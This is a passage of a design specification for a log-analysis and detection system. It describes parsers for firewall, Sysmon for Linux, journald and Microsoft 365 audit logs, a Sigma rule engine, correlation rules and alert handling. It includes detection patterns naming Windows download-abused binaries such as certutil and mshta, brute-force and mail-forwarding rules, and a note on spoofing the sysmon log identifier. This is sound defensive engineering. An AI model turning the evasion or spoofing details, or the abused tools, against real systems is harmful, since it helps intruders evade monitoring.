`user` is `user` (for traffic, also `unauthuser`); `source.ip` is `srcip`, `remip` for VPN logs, or the address in `ui` (`https(203.0.113.9)`). `destination.ip`, `destination.port`, `network.transport` (from `proto`) and `observer.vendor`, `observer.product`, `observer.name` and `observer.serial_number` are added. Logsources are `{product: fortigate, service: <type>}`, the shape SigmaHQ's seven FortiGate rules use (`service: event`). Traffic logs do not get `{category: firewall}`: SigmaHQ's generic firewall rules name their fields `src_ip` and `dst_port`, and mapping field names per source is S25's.

### 4.7 Sysmon for Linux (S15)

`packages/server/src/parsers/sysmon-linux/`: the events Sysmon for Linux writes to syslog, one XML event per message, as rsyslog stores them in `/var/log/syslog`:

```text
2026-10-21T14:03:12.131204-05:00 app-01 sysmon: <Event><System><Provider Name="Linux-Sysmon" Guid="{ff032593-a8d3-4f13-b0d6-01fc615a0f97}"/><EventID>1</EventID>...<Channel>Linux-Sysmon/Operational</Channel><Computer>app-01</Computer>...</System><EventData><Data Name="RuleName">-</Data><Data Name="UtcTime">2026-10-21 19:03:12.127</Data>...<Data Name="ParentUser">-</Data></EventData></Event>
```

Sysmon opens syslog as `sysmon`, with the `user` facility and no pid, and formats each event with pugixml (raw, without a declaration). The source is `line`, so an NDJSON object's `message` holds the line (Fluent Bit's `tail`). The header is read as in §4.5 (RFC 3164, the RFC 3339 time rsyslog writes in its place, or RFC 5424, with or without `<PRI>`), and a line may also be the bare XML; a header whose program is not `sysmon` rejects the line.

The XML (`xml.ts`) is read by a reader of this one schema, not a general XML parser: one `Event` holding one `System` and at most one `EventData`; in `System`, elements with attributes and text, of which it keeps `Provider`'s `Name`, `EventID`, `TimeCreated`'s `SystemTime`, `Channel` and `Computer`; in `EventData`, `Data` elements, kept as `Name` and text in order. Limits: 65,536 characters (`MAX_LINE_LENGTH`, where a longer line is cut), three levels, 320 elements, 8 attributes per element of at most 1,024 characters, names of at most 64 ASCII characters. It decodes the five predefined entities and character references, which pugixml writes for `&`, `<`, `>`, `"` and control characters; a reference to NUL, a surrogate or a code point past Unicode is rejected. A DOCTYPE, any other entity, comments, CDATA, processing instructions (the XML declaration included), text where the schema has elements and anything after the event are rejected, with a fixed reason that never quotes the input. The reader makes one pass with an index, so its time is linear in the input; what hostile input costs is measured in `docs/decisions/S15.md` (S15-04).

An event that ends early is not hostile input: rsyslog cuts a message at its size limit, 8 KB by default, and a line is read up to `MAX_LINE_LENGTH`. When the input ends after `System` does, the event is read up to the cut: the `Data` elements that arrived whole and what arrived of the value the cut fell in, with `log.flags: truncated` in its fields. Everything before the cut is checked as above. The rules see the fields before the cut and none after it, so text past the cut is not matched and a filter on a later field cannot leave the event out. Input that ends before `System` does is rejected: it has no `EventID` to be read by (S15-R01, `docs/decisions/S15-review.md`; the session rejected every cut event, S15-03, which hid a process with a padded command line and every child of a service with a long one).

Mapping (`event.ts`): `sysmonLinuxParts` takes the envelope (`EventID`, provider, channel, computer) and the event data as name/value pairs, not XML, so every reader of these events shares it. Sysmon for Linux writes event IDs 1, 3, 4, 5, 9, 10 (for `ptrace`), 11, 16, 23 and 255, which mean what they mean on Windows: the table of §4.4 gives their action, category and Sigma categories. Event 100 (an eBPF program loaded) exists on Linux only; it is `ebpf_program_load`, category driver, with no Sigma category. Linux-only IDs are a table of their own (`LINUX_ONLY_EVENTS`). Logsources are `{product: linux, category: <c>}` for each Sigma category, then `{product: linux, service: sysmon}`. The provider must be `Linux-Sysmon` or absent; an event of another provider is rejected.

Fields: the event data under Sysmon's names (`Image`, `CommandLine`, `CurrentDirectory`, `User`, `ParentImage`, `DestinationIp`, `TargetFilename`, ...), by the rules of §4.4 (names that are not field names left out, the first value of a name winning, at most 256); from the envelope `EventID` and `Provider_Name` always, `Channel` and `Computer` when the data has none, `event.code` and `event.provider`, from which `db/logsources.ts` rebuilds the logsources; and the ECS-style keys of Sysmon on Windows. Values stay as logged: Sysmon writes `-` for a value it does not have, which the Sigma field keeps and the ECS-style key leaves out. `user` is `User` (a Linux account has no domain); `srcIp`/`srcPort` come from `SourceIp`/`SourcePort` for event 3, as on Windows. Time is `UtcTime`, else `SystemTime`, both UTC, else the syslog header's; `host` is `Computer`, else the header's host name, else the request's. `message` is the line.

The parent process: when Sysmon cannot resolve the parent of a new process it writes the zero GUID and `-` in `ParentImage`, `ParentCommandLine` and `ParentUser`, and for the child of a thread other than the main one (a JVM's request threads, any multithreaded server) the thread's id in `ParentProcessId` (microsoft/SysmonForLinux#253). Centinela keeps what was logged and does not guess the parent, so a rule that tests `ParentImage` or `ParentCommandLine` cannot match such a child. `docs/DETECTION.md` explains the gap, and `npm run rules:report` lists the vendored Linux rules that read those fields.

### 4.8 journald (S15)

`packages/server/src/parsers/journald.ts`: one journal entry as JSON, as `journalctl -o json` writes it and as Fluent Bit's `systemd` input sends it (journald's names, its `Lowercase` and `Strip_Underscores` options off, their default). The source is `object`.

```json
{"__CURSOR":"s=...;i=1a2b3;b=...","__REALTIME_TIMESTAMP":"1792609392131204","_HOSTNAME":"bastion-01","SYSLOG_IDENTIFIER":"sshd","SYSLOG_PID":"4123","SYSLOG_FACILITY":"4","PRIORITY":"6","MESSAGE":"Failed password for root from 203.0.113.45 port 50122 ssh2","_PID":"4123","_UID":"0","_COMM":"sshd","_SYSTEMD_UNIT":"ssh.service","_TRANSPORT":"syslog"}
```

Values are text; journald writes an array of bytes for data that is not printable UTF-8 (decoded as UTF-8) and an array of values for a field an entry repeats (the first is read). `journalctl` writes `null` for a field over 4,096 bytes unless it runs with `--all`: a `null` MESSAGE rejects the entry with a reason that says so. The entry is checked with zod: the fields Centinela reads must have one of these shapes, and others are ignored. An entry without MESSAGE is rejected.

An entry may be longer than a line: its message sits inside JSON, as text or as one number per byte, and Sysmon writes events over 64 KB. Entries up to 1 MiB are read (`MAX_JOURNAL_ENTRY_LENGTH`, sixteen lines' worth; a syslog datagram carries about 200 KB, so no entry Sysmon's message can make is longer), and the message of each is cut at `MAX_LINE_LENGTH` like every line. `npm run ingest` reads a journal file with that limit, where it cuts the lines of other sources at `MAX_LINE_LENGTH`. A longer entry is rejected: cut JSON is not JSON (S15-R01).

Routing, by `SYSLOG_IDENTIFIER`, else the trusted `_COMM`:

- `sysmon`, with XML in MESSAGE, from a sender journald knows as `sysmon` (`_COMM` is `sysmon` or absent) and as root (`_UID` is 0 or absent): a Sysmon for Linux event, read and mapped as in §4.7, an event that ends early included. Any local user can log under that identifier (`logger -t sysmon`); such an entry stays an ordinary message.
- anything else: classified like an auth.log line (§4.1), with the logsources of a `linux` syslog sender (§4.5): `{product: linux, service: <program>}`, then `{product: linux, service: auth}` for the `auth` and `authpriv` facilities and `{product: linux, service: syslog}` for the others. An sshd or sudo entry gives the event its auth.log line gives, with journald's fields added (`test/parsers/journald.test.ts` compares them).

Fields: for every entry, `log.syslog.facility.*` and `log.syslog.severity.*` (from `SYSLOG_FACILITY` and `PRIORITY`), `journald.cursor`, and what journald itself knows about the program that logged (`journald.pid`, `journald.uid`, `journald.gid`, `journald.process.name`, `journald.process.executable`, `journald.process.command_line`, `systemd.unit`, `systemd.transport`); for an ordinary message also `process.name` (the program) and `process.pid` (`SYSLOG_PID`, else `_PID`). Time: Sysmon's own time for its events; else `_SOURCE_REALTIME_TIMESTAMP` (when the message was sent), `__REALTIME_TIMESTAMP` (when journald received it), the shipper's `date`, `SYSLOG_TIMESTAMP` (read like an RFC 3164 time, §4.1) and the receive time; a time that is named and does not parse rejects the entry. `date` is how Fluent Bit sends the journal's time of an entry (S14b): its `systemd` input sends the fields of the entry, which do not include `__REALTIME_TIMESTAMP`, and keeps that time as the record's, which the output of a host's configuration writes under `date` (§2.5). It is read as ISO 8601 in UTC, or as a number of seconds or of milliseconds since the epoch; no journal field can have that name, since journald takes upper-case letters, digits and `_`. `host` is Sysmon's `Computer` for its events, else `_HOSTNAME`, else the request's. `message` is the decoded MESSAGE, what the program logged, so keyword rules search it as they search an auth.log line. `db/logsources.ts` rebuilds the logsources from `event.code` (Sysmon's events only), `process.name`, `log.syslog.facility.code` and `action`.

### 4.9 Microsoft 365 (S17)

`packages/server/src/parsers/m365/`: one record of Microsoft 365's unified audit log as the Office 365 Management Activity API returns it (Microsoft's "Office 365 Management Activity API schema"), or the connector's envelope around one (§2.6):

```json
{"m365":{"Id":"…","RecordType":15,"CreationTime":"2026-12-07T10:55:00","Operation":"UserLoginFailed","OrganizationId":"…","UserId":"ana@example.org","ActorIpAddress":"203.0.113.20","LogonError":"InvalidUserNameOrPassword","ErrorCode":"50126"},"domains":["example.org","example.onmicrosoft.com"]}
```

A record must be a JSON object with the common schema's `Id`, `RecordType` (an integer), `CreationTime` and `Operation`; otherwise the line is rejected (`not a Microsoft 365 audit record`). The envelope adds the organization's mail domains from the connector's settings (at most 50 domain names; anything else in it makes the line `invalid Microsoft 365 envelope`) and is read once: a record that is itself an envelope stays a record. A record sent by a shipper or read from a file has no envelope and no domains.

- Time: `CreationTime`, which Microsoft documents as UTC and writes without an offset; one with an offset keeps it. A record without a readable time is rejected (`invalid timestamp`).
- Host: the request's; for the connector, its name. A record names no machine.
- User: `UserId`, the user principal name of whoever acted, with A to Z lower-cased, so one account is one correlation group however it was typed.
- Address: `ClientIP`, else `ActorIpAddress` (Entra ID records, where the schema says `ClientIP` is null), else `ClientIPAddress` (mailbox records); a port after an address is removed.
- Fields (§3.1): the record's scalar properties under their own names, then the pairs of `ExtendedProperties` and `Parameters` where the record has no property of that name, then `ModifiedProperties.<Name>.NewValue` and `.OldValue`; names outside `^[A-Za-z][A-Za-z0-9_]{0,127}$` (dots allowed after the first character for `ModifiedProperties`, which Entra ID writes as `Role.DisplayName`) stay out, at most 256, the first value of a name winning. `event.provider` is `Workload`, `event.code` the record type, `organization.id` the tenant, `user.target.name` the account an Entra ID change (record type 8) was made to, from `ObjectId` or `Target`, and `m365.role` the role of a role change.
- Forwarding: the addresses in `ForwardTo`, `ForwardAsAttachmentTo` and `RedirectTo` (inbox rules) and `ForwardingSmtpAddress` and `ForwardingAddress` (`Set-Mailbox`), split on separators, each piece checked on its own, `smtp:` removed, at most 100, are `m365.forward_to`. `m365.forward_external` is true when one of them is outside the envelope's domains and the domains below them, or, without an envelope, outside the domain of the user who made the change. Reading fails closed (S17-R10): a piece with an `@` that is not a plain address (letters outside ASCII, a final dot, two `@`, an address literal) is kept as an address, lower-cased, its domain in ASCII form when it has one (`exämple.net` is `xn--exmple-cua.net`), cut to 320 characters, and it is outside unless that domain is inside. A recipient named by display name, alias or GUID, which these parameters also take, is not an address and is not resolved.

Operations are compared without regard to case, spaces around them or a final period (Microsoft writes `Add user.` in one page and `Add User.` in another):

| Operation | action | category | outcome |
| --- | --- | --- | --- |
| `UserLoggedIn`, `UserLoginFailed` | `m365_signin` | authentication | `failure` for `UserLoginFailed`, any `LogonError`, or an `ErrorCode` other than `0`; `success` otherwise. `ResultStatus` is not used: for these records it says only that the HTTP operation succeeded |
| `Add member to role.`, `Remove member from role.` | `m365_role_member_added`, `m365_role_member_removed` | iam | from `ResultStatus` |
| `Add user.`, `Update user.`, `Reset user password.` | `m365_user_created`, `m365_user_changed`, `m365_password_reset` | iam | from `ResultStatus` |
| `Disable Strong Authentication.` | `m365_mfa_disabled` | iam | from `ResultStatus` |
| `User deleted security info`, `Admin deleted security info` | `m365_mfa_method_removed` | iam | from `ResultStatus` |
| `New-InboxRule`, `Set-InboxRule`, `Remove-InboxRule` | `m365_inbox_rule_created`, `m365_inbox_rule_changed`, `m365_inbox_rule_removed` | configuration | from `ResultStatus` |
| `UpdateInboxRules` (desktop Outlook) | `m365_inbox_rules_updated` | configuration | from `ResultStatus` |
| `Set-Mailbox` | `m365_mailbox_changed` | configuration | from `ResultStatus` |
| anything else | `other` | other | from `ResultStatus` |

`ResultStatus` gives `success` for `Succeeded`, `Success` and `True` (Exchange administration), `failure` for `Failed`, `Failure` and `False`, and `unknown` for anything else, `PartiallySucceeded` included. Logsources are `{product: m365, service: audit}` for every record: SigmaHQ's `m365` rules under `service: audit` test these records' own field names, while its `exchange`, `threat_detection` and `threat_management` rules test another collector's shape (`eventSource`, `eventName`, `status`), so routing records there would only look like coverage (S17-10). `db/logsources.ts` gives stored `m365_audit` events the same.

## 5. Sigma engine (`packages/server/src/detection`)

Reference semantics: the Sigma specification (https://github.com/SigmaHQ/sigma-specification) and pySigma's behavior. When this section and pySigma disagree, follow pySigma and record it in your session's `docs/decisions/S<N>.md` — except where this document states a deliberate deviation (D-010 in §6).

### 5.1 Loading

- One YAML document per file (`yaml` package, `uniqueKeys: true`); multi-document files are unsupported.
- Required: `title`, `id` (UUID), `logsource` (not for correlations), `detection` with `condition` (or `correlation`).
- Skip `status: deprecated` and `status: unsupported`.
- Metadata per §3.3. Rules are compiled once at startup; reloading is out of scope.

### 5.2 Logsource routing

A rule applies to an event when, for at least one entry of `event.logsources`, every key the rule's `logsource` sets (`product`, `service`, `category`) equals that entry's value (case-insensitive). Keys the rule does not set are ignored, so `{product: linux}` applies to every Linux event. `definition` is documentation only. Build an index from logsource to compiled rules at load time.

### 5.3 Value matching and modifiers

Selections:

- A map: every field must match (AND). A list of values for a field: any value matches (OR), unless `|all`.
- A list of maps: any map matches (OR).
- A plain list of values (keywords): any value appears in `message` (OR, or AND with `|all`). Keyword values are implicitly wrapped in `*…*` (substring search).

Field names (S11): a rule finds a field without regard to ASCII case, because shippers rename keys: `CommandLine` in a rule matches an event key `commandline`. A key with the rule's exact spelling wins; otherwise the first key in the event's own order that differs only in the case of A to Z. No other character folds, so `İ` or the Kelvin sign never stand for `i` or `k`. This holds wherever a rule names a field: detection items, `fieldref`, `group-by` and `condition.field`, and `npm run rules:lint` compares field names the same way. It costs nothing measurable: the lookup runs only when the exact key is missing and compares lengths first (`docs/decisions/S11.md`, S11-05).

Strings:

- Case-insensitive by default. `*` matches any sequence (including empty), `?` exactly one character.
- Escaping (pySigma `SigmaString`): `\*`, `\?` and `\\` produce a literal `*`, `?` and `\`. A backslash followed by any other character is a literal backslash (so Windows paths need no escaping).
- Numbers in rules are compared as their decimal string form against the field's string form.
- `null`: matches when the field is absent, null or the empty string. `''` matches only the empty string.
- A field missing from the event never matches a non-null value.

| Modifier | Meaning |
| --- | --- |
| `contains` / `startswith` / `endswith` | wrap the value as `*v*` / `v*` / `*v` |
| `all` | every value in the list must match |
| `windash` | every `-` or `/` that starts an option — preceded by the start of the value or a non-word character and followed by a word character (pySigma's `\B[-/]\b`) — may be any of `-`, `/`, `–` (U+2013), `—` (U+2014), `―` (U+2015); positions vary independently (all combinations), so `' -s -i cmd'` also matches `' /s -i cmd'` |
| `re` | regular expression, unanchored, case-sensitive; sub-modifiers `i` (ignore case), `m` (multiline), `s` (dot matches newline). See §5.6 |
| `cased` | case-sensitive comparison |
| `base64` | match the standard base64 encoding of the value |
| `base64offset` | match any of the three offset encodings (pySigma algorithm below); used with `contains` |
| `utf16le` / `wide`, `utf16be`, `utf16` | encode the value in that encoding before `base64`/`base64offset` (`utf16` adds a BOM) |
| `cidr` | the field is an IP address inside the given IPv4/IPv6 network |
| `exists` | `true`: field present and not null; `false`: absent or null |
| `lt` / `lte` / `gt` / `gte` | numeric comparison; non-numeric field values never match |
| `fieldref` | the field equals the value of the field named by the value (case-insensitive) |
| `expand` | unsupported (placeholders) |

`base64offset` (pySigma):

```text
for i in 0, 1, 2:
  encoded = base64(i spaces + value)
  start   = [0, 2, 3][i]
  end     = [none, -3, -2][(len(value) + i) % 3]
  variant = encoded[start:end]
```

### 5.4 Condition grammar

```text
condition  := or_expr
or_expr    := and_expr ( "or" and_expr )*
and_expr   := not_expr ( "and" not_expr )*
not_expr   := "not" not_expr | primary
primary    := "(" or_expr ")" | quantifier | identifier
quantifier := ( "1" | "any" | "all" ) "of" ( pattern | "them" )
identifier := [A-Za-z0-9_]+
pattern    := identifier characters plus "*" wildcards
```

Keywords are case-insensitive. `them` means every search identifier except those starting with `_`. A pattern that matches no identifier makes the rule unsupported. A `condition` given as a list means the OR of its items.

### 5.5 Unsupported features

Skip the rule and record `unsupportedReason` (a short code plus detail, e.g. `modifier:expand`, `condition:aggregation`, `regex:not-re2`): aggregation syntax in conditions (`| count() by …`), `near`, `timeframe` outside correlation rules, `expand`, unknown modifiers, multi-document YAML, regexes the linear-time engine cannot compile.

### 5.6 Regex safety and limits

- Compile `|re` patterns with a linear-time engine (`re2-wasm`). Patterns RE2 cannot express (backreferences, lookaround) make the rule unsupported. If `re2-wasm` proves unusable, fall back to native `RegExp` with a 4,096-character input cap per field plus a static ReDoS check, and record the decision.
- Truncate every field value to 8,192 characters before matching (`message` is already truncated at ingest).
- Precompute lower-cased patterns at compile time; lower-case event values once per event (cache per field).
- Translate simple wildcard patterns to `startsWith`/`endsWith`/`includes`/equality instead of regexes.

## 6. Correlation engine

Format: the Sigma correlation rules specification (subset). Example:

```yaml
title: SSH brute force from a single source
id: 6c1f0b6e-5f5a-4e61-9a0e-1f2b3c4d5e6f
name: centinela-ssh-bruteforce
status: experimental
description: Ten or more failed SSH logins from one source IP within five minutes.
author: DavidRamPari
correlation:
  type: event_count
  rules:
    - centinela-ssh-auth-failure
  group-by:
    - source.ip
    - host.name
  timespan: 5m
  condition:
    gte: 10
  generate: false
level: high
tags:
  - attack.credential-access
  - attack.t1110.001
falsepositives:
  - Automation retrying with an expired password
```

Semantics:

- `rules` reference other rules by `name` (preferred) or `id`. A reference can point to a Sigma rule or to another correlation rule (chaining). Unknown references and cycles make the correlation unsupported.
- Chaining: when a referenced correlation fires, that firing counts as one match for the outer correlation, at the time of its last contributing event and with the group-by values of its group. The inner rule's `group-by` must contain every field of the outer `group-by`. Evaluate correlations in dependency order.
- `group-by` values come from `fields`; an event missing a group-by field does not take part in that correlation. Group key format: `field=value` pairs joined by `,` in the declared order.
- `timespan`: integer plus `s`, `m`, `h` or `d`.
- `event_count`: number of matches for the group within `[t − timespan, t]`.
- `value_count`: number of distinct values of `condition.field` within the window.
- `temporal`: every referenced rule matched at least once for the group within the window, in any order. `temporal_ordered`: in the listed order.
- `condition` operators: `gt` and `gte` only (several combine with AND), evaluated after each new match. `lt`, `lte` and `eq` (absence-style rules) are unsupported in this version.
- When a correlation fires, emit one candidate linking the contributing events (at most 100), then clear that group's window so the next alert needs a fresh window.
- `generate` (default `false`): when false, the Sigma rules it references are building blocks and do not create alerts of their own. A Sigma rule is a building block only if every correlation that references it has `generate: false`. Referenced correlation rules keep alerting either way (Centinela's choice, D-010; pySigma silences them too).
- Event time only: the engine never reads a clock. The pipeline hands it events in order with their detection time (§6.2). An event that still arrives out of order is accepted up to 60 s behind its group's newest match; older ones are stored but ignored by correlation. A group is evicted one `timespan` after it last took a match, counted on the watermark (the newest detection time seen). For events in order that is the match's own time. A late match is evaluated with the watermark already ahead of it, so its group stays open for one `timespan` from that moment: a machine whose clock is behind, or one sending what it held back during an outage, keeps its windows from one request to the next (`docs/decisions/S12.md`, S12-07).

### 6.1 Centinela's rules

S2 writes these rules exactly as specified; S1 uses the same names in `samples/ground-truth.json`. Thresholds are set so the scenarios in §4.3 fire and the background traffic does not.

Base rules (`rules/centinela/`, Sigma format, ECS-style fields from §3.1):

| Name | Logsource | Detection | Level | Used by |
| --- | --- | --- | --- | --- |
| `centinela-ssh-auth-failure` | `product: linux`, `service: sshd` | `event.action: ssh_login` and `event.outcome: failure` | low | ssh-bruteforce, ssh-password-spraying (building block) |
| `centinela-ssh-auth-success` | `product: linux`, `service: sshd` | `event.action: ssh_login` and `event.outcome: success` | informational | ssh-bruteforce-success (building block) |
| `centinela-sudo-auth-failure` | `product: linux`, `service: sudo` | `event.action: sudo_auth_failure` | low | alerts on its own |
| `centinela-sudo-user-not-in-sudoers` | `product: linux`, `service: sudo` | `event.action: sudo_not_in_sudoers` | medium | alerts on its own |
| `centinela-user-created` | `product: linux`, `service: auth` | `event.action: user_created` | low | privileged-account-created (also alerts) |
| `centinela-user-added-to-privileged-group` | `product: linux`, `service: auth` | `event.action: user_added_to_group` and `group.name` in `sudo`, `wheel`, `adm`, `root` | medium | privileged-account-created (also alerts) |
| `centinela-web-not-found` | `category: webserver` | `http.response.status_code: 404` | informational | web-scanning-burst (building block) |
| `centinela-win-lolbin-network-connection` | `product: windows`, `category: network_connection` | `Image` ends with `\certutil.exe`, `\bitsadmin.exe`, `\mshta.exe` or `\regsvr32.exe`, `Initiated: 'true'`, `DestinationIp` outside private, loopback, link-local and unique-local ranges (S5) | medium | alerts on its own |
| `centinela-win-lolbin-file-drop` | `product: windows`, `category: file_event` | the same `Image` list, `TargetFilename` not in `\CryptnetUrlCache\` or `\INetCache\` (S5) | medium | alerts on its own |
| `centinela-win-logon-failure` | `product: windows`, `service: security` | `event.action: windows_logon` and `event.outcome: failure` (S13) | low | win-bruteforce (building block) |
| `centinela-win-logon-success` | `product: windows`, `service: security` | `event.action: windows_logon` and `event.outcome: success` (S13) | informational | win-bruteforce-success (building block) |
| `centinela-win-audit-log-cleared` | `product: windows`, `service: security` | `event.action: audit_log_cleared` (S13) | high | alerts on its own |
| `centinela-win-local-admin-group-member-added` | `product: windows`, `service: security` | `event.action: user_added_to_group` and `group.id: S-1-5-32-544`, the built-in Administrators group in every language (S13) | medium | alerts on its own |
| `centinela-m365-signin-failure` | `product: m365`, `service: audit` | `event.action: m365_signin` and `event.outcome: failure` (S17, `rules/centinela/m365/`) | low | m365-bruteforce (building block) |
| `centinela-m365-signin-success` | `product: m365`, `service: audit` | `event.action: m365_signin` and `event.outcome: success` (S17) | informational | m365-bruteforce-success (building block) |
| `centinela-m365-mail-forwarding-external` | `product: m365`, `service: audit` | `event.action` in `m365_inbox_rule_created`, `m365_inbox_rule_changed`, `m365_mailbox_changed`, `m365.forward_external: 'true'`, not `event.outcome: failure` (S17) | high | alerts on its own |
| `centinela-m365-admin-role-granted` | `product: m365`, `service: audit` | `event.action: m365_role_member_added`, not `event.outcome: failure` (S17) | high | alerts on its own |
| `centinela-m365-mfa-removed` | `product: m365`, `service: audit` | `event.action` in `m365_mfa_disabled`, `m365_mfa_method_removed`, not `event.outcome: failure` (S17) | high | alerts on its own |

Correlation rules (`rules/correlation/`):

| Name | Type | Rules | Group-by | Timespan | Condition | `generate` | Level | ATT&CK |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `centinela-ssh-bruteforce` | `event_count` | `centinela-ssh-auth-failure` | `source.ip`, `host.name` | 5m | `gte: 10` | false | high | T1110.001 |
| `centinela-ssh-password-spraying` | `value_count` (`field: user.name`) | `centinela-ssh-auth-failure` | `source.ip` | 10m | `gte: 10` | false | high | T1110.003 |
| `centinela-ssh-bruteforce-success` | `temporal_ordered` | `centinela-ssh-bruteforce`, `centinela-ssh-auth-success` | `source.ip` | 30m | — | false | critical | T1110.001, T1078 |
| `centinela-privileged-account-created` | `temporal_ordered` | `centinela-user-created`, `centinela-user-added-to-privileged-group` | `user.name`, `host.name` | 10m | — | true | high | T1136.001, T1098 |
| `centinela-web-scanning-burst` | `event_count` | `centinela-web-not-found` | `source.ip`, `host.name` | 2m | `gte: 50` | false | medium | T1595.002 |
| `centinela-win-bruteforce` | `event_count` | `centinela-win-logon-failure` | `source.ip`, `host.name` | 5m | `gte: 10` | false | high | T1110.001 |
| `centinela-win-bruteforce-success` | `temporal_ordered` | `centinela-win-bruteforce`, `centinela-win-logon-success` | `source.ip` | 30m | — | false | critical | T1110.001, T1078 |
| `centinela-m365-bruteforce` | `event_count` | `centinela-m365-signin-failure` | `user.name`, `host.name` | 10m | `gte: 10` | false | high | T1110.001 |
| `centinela-m365-bruteforce-success` | `temporal_ordered` | `centinela-m365-bruteforce`, `centinela-m365-signin-success` | `user.name`, `host.name` | 30m | — | false | high | T1110.001, T1078.004 |

A staff member who mistypes a password twice and then logs in never reaches `centinela-ssh-bruteforce`, so `centinela-ssh-bruteforce-success` (which chains on it) cannot fire on background traffic. The Windows pair works the same way; a sign-in at the console carries no source address (Windows logs `127.0.0.1` or `-`), and a match without a `group-by` field takes no part, so only typos from the network could add up. The Microsoft 365 pair (S17) groups by account and connector instead of address: attacks on cloud accounts come from many addresses, and the host is the connector, so the same account name in two organizations is two groups. Its success is `high`, not `critical`: without the device or the address, a sign-in after failures says less than a shell on a server ([decisions/S17.md](decisions/S17.md), S17-11).

### 6.2 Ordering of live events (S12)

With several machines sending at the same moment, batches interleave, and three things depend on the order of evaluation: which events a correlation fires on, whether its window was already cleared, and whether a match folds into an open alert (§7). The pipeline makes the result independent of arrival order, within a stated bound.

**Definitions.**

- *Evaluation* of an event is `Detector.process` followed by `AlertSink.upsert` and publishing.
- *Detection time* is `min(ts, receivedAt)`: an event cannot have happened after Centinela received it. The stored `ts` is never changed. The detector and the alerts it raises only ever see detection time.
- The *order key* is `(detection time, host, source, id)`. Ids are assigned in line order, so the events of one stream keep the order they were written in, and the key does not depend on how streams interleave.
- The *reference run* stores a set of events, in any order of streams, and evaluates them in order-key order.

**Rules** (`packages/server/src/pipeline/reorder.ts` and `orchestrator.ts`).

1. Events are stored on arrival and then enter the reorder buffer. Evaluation happens when an event leaves it.
2. `horizon` is the newest detection time seen minus `REORDER_WINDOW_SECONDS`. After each batch enters, every buffered event at or before the horizon is released, in order-key order.
3. When no ingest call has arrived for `REORDER_IDLE_MS`, everything buffered is released. The wall clock decides when to stop waiting; it never enters the evaluation of a rule. The time is counted from the end of the last call, and a call that is still running when it passes starts the wait again.
4. The buffer holds at most `REORDER_MAX_EVENTS`; when it is full the oldest events are released early.
5. An event that arrives with an order key before the last released one is *late*. It is evaluated on arrival, before the events its batch releases, and counted (`ingest_streams.late`, `IngestSummary.late`, `Pipeline.stats().late`). Correlations treat it as §6 says.
6. An event whose `ts` is more than `MAX_FUTURE_SKEW_SECONDS` ahead of `receivedAt` is rejected (`timestamp too far in the future`), and one whose `ts` is not a date, or lies before year 1, is rejected (`invalid timestamp`). PostgreSQL has no year 0 and would refuse the event (§2.3).

**Guarantee.** If no event of a run is late and none is released early by rule 4, the alerts are those of the reference run: the same rules, dedup keys, first and last seen times, counts and linked events. Late and early events are counted, so a run can always be told to be exact or not. `test/pipeline/live-order.test.ts` checks it on the demo data, small and full, cut into batches of one to five seconds per stream and delivered in seeded shuffles.

**Why rule 6 and detection time exist.** Before S12 a single event with a far-future timestamp blinded correlation (`docs/decisions/S10.md`, S10-04): its group's newest time jumped ahead, so every real match was more than 60 seconds late and ignored, and the engine's watermark jumped, so every later flush evicted the open windows of all groups. Now the detector never receives a time ahead of the server's clock.

**Acknowledgement.** `ack=evaluated` (the default, and the only mode of the upload route and the command line) releases everything up to the call's newest event before answering, so the summary's alert counts are final. `ack=stored` answers as soon as the events are stored: `IngestSummary.pending` is how many of them still wait, and the alert counts only cover what was evaluated while the call ran. Shippers use `ack=stored`. A file replayed after another file that covered the same time arrives late, by rule 5, and is evaluated in its own order: that is how `npm run demo` and `npm run ingest` replay one file per call.

### 6.3 Detector checkpoint (S12)

Correlation windows and the reorder buffer live in memory (D-003). The server saves them so that a restart does not lose them (`detector_checkpoints`, §8.1).

- The snapshot holds, per correlation rule with open windows, its groups with their matches and the watermark at which each last took one; the ids and detection times of the buffered events; the last released order key; and the newest detection time. A rule's state is keyed by its id and a fingerprint of its correlation block (type, rules, `group-by`, timespan, thresholds, field), so state saved for a rule that changed or disappeared is dropped and the rest is kept.
- The snapshot is JSON, compressed, with a version. A snapshot of another version, or one that fails validation (its shape, a time no date can hold, a timestamp that is not a date), is not used: the detector starts clean and the position is kept.
- The server writes the checkpoint when it shuts down cleanly (after the last request, before the pool closes) and every `DETECTOR_CHECKPOINT_SECONDS` while something changed. The command line and the demo keep their state for the length of a run and never write one.
- On start (`Pipeline.restore`, which `ingest` waits for) the server restores the snapshot, reads the buffered events back by id, then reads every event stored after the checkpoint's position by a stream that is not the command line's, in id order, and hands them to the buffer. On its first start against a database it only marks the newest stored event as its position.
- A restore that fails because the database does (reading the checkpoint, the buffered events or the events after the position) fails as a whole. The checkpoint is left as it is, what the attempt had put into the buffer and the detector is forgotten, and the next call that needs the state (`ingest`, `checkpoint`) tries again. The persisted rule flags are loaded before the restore evaluates anything, whichever call starts it.
- **Clean restart: exact.** The alerts of a run with a clean restart in the middle equal those of the same run without it.
- **Crash: at least once.** Events evaluated after the last checkpoint are evaluated again from the restored state. No stored event stays unevaluated, and a match that already raised an alert folds into that alert instead of raising a second one, but the alert's `count` can include the repeated matches of at most one checkpoint interval.
- Still one evaluating process. A second server process against the same database is out of scope until phase 6.

## 7. Alerts

- Dedup key: `ruleId|groupKey` for correlations; `ruleId|host|<entity>` for single-event rules, where entity is the first present of `source.ip`, `user.name`, `Image`, otherwise empty.
- Suppression: if an alert with the same dedup key is `new` or `acknowledged` and its `lastSeen` is within 15 minutes of the new match, increment `count`, extend `lastSeen`, add event links (at most 100) and merge entities; otherwise create a new alert. S4 enforces this inside a transaction.
- Lifecycle: `new` → `acknowledged` → `closed`. Closing requires `resolution`. `closed` → `new` (reopen) is allowed. Every change updates `updatedAt` (and, after S6, writes the audit log).
- Sorting weight: informational 1, low 2, medium 3, high 4, critical 5.

### 7.1 Monitors (S14)

A monitor watches Centinela's own inputs instead of events and raises `system` alerts (`ruleType: 'system'`) through the same alert sink as rules, so they fold, dedup, triage and stream like any alert. Monitors live in `packages/server/src/monitors/`, each with fixed metadata (`MonitorMeta` in `packages/shared`: id `centinela-<name>`, level, title and description in English and Spanish, techniques, and tactics derived from them through the ATT&CK data as for rules). An alert's `ruleId` is the monitor's id, its author `Centinela`, its license MIT and its rule link null; `GET /api/alerts/:id` answers with `monitor` instead of `rule`.

A silence cannot be measured in event time, so monitors run on the wall clock: the server runs them every minute, one run at a time, and stops them before it closes. They are outside the detection engine and outside its determinism guarantee (§6), and tests run them with an injected clock.

